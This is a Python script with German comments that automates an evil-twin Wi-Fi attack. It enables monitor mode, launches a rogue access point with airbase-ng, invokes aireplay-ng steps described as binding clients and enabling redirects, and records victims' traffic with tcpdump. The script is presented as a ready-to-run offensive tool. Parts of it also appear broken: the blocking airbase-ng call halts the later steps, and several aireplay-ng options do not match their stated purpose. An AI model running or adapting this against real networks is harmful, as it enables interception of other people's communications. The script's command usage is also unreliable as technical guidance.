import subprocess
import time
import os
import logging
from datetime import datetime

# Konfiguration
INTERFACE = "wlan0"           # Dein WLAN-Adapter
CHANNEL = 6                  # Channel des Ziel-Netzes
ESSID = "EvilTwin-AP"        # Name des Evil Twin-AP
BSSID = "00:11:22:33:44:55"  # BSSID des Ziel-Netzes
OUTPUT_DIR = "/root/evil_twin_logs"
LOG_FILE = os.path.join(OUTPUT_DIR, f"evil_twin_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")

# Logging einrichten
os.makedirs(OUTPUT_DIR, exist_ok=True)
logging.basicConfig(filename=LOG_FILE, level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

def log(message):
    logging.info(message)
    print(message)

def run_command(command):
    log(f"🔧 Ausführung: {command}")
    result = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    if result.returncode != 0:
        log(f"❌ Fehler: {result.stderr}")
    return result

def start_monitor_mode():
    log("🔧 Monitor-Modus aktivieren...")
    run_command(f"airmon-ng start {INTERFACE}")

def start_evil_twin_ap():
    log("📡 Evil Twin AP starten...")
    run_command(f"airbase-ng -e \"{ESSID}\" -c {CHANNEL} {INTERFACE}")

def bind_clients():
    log("🔁 Clients an Evil Twin binden...")
    run_command(f"aireplay-ng -D -e \"{ESSID}\" -c {BSSID} {INTERFACE}")

def enable_redirects():
    log("🔄 Redirects aktivieren...")
    run_command(f"aireplay-ng -F -e \"{ESSID}\" -c {BSSID} {INTERFACE}")

def capture_traffic():
    log("📸 Pakete sammeln...")
    pcap_file = os.path.join(OUTPUT_DIR, f"evil_twin_capture_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcap")
    run_command(f"tcpdump -i {INTERFACE} -w {pcap_file} -U")

def stop_monitor_mode():
    log("🔧 Monitor-Modus beenden...")
    run_command(f"airmon-ng stop {INTERFACE}")

def main():
    try:
        start_monitor_mode()
        start_evil_twin_ap()
        bind_clients()
        enable_redirects()
        capture_traffic()
        log("✅ Operation läuft. Drücke Strg+C, um abzubrechen...")
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        log("🛑 Abbruch...")
    finally:
        stop_monitor_mode()

if __name__ == "__main__":
    main()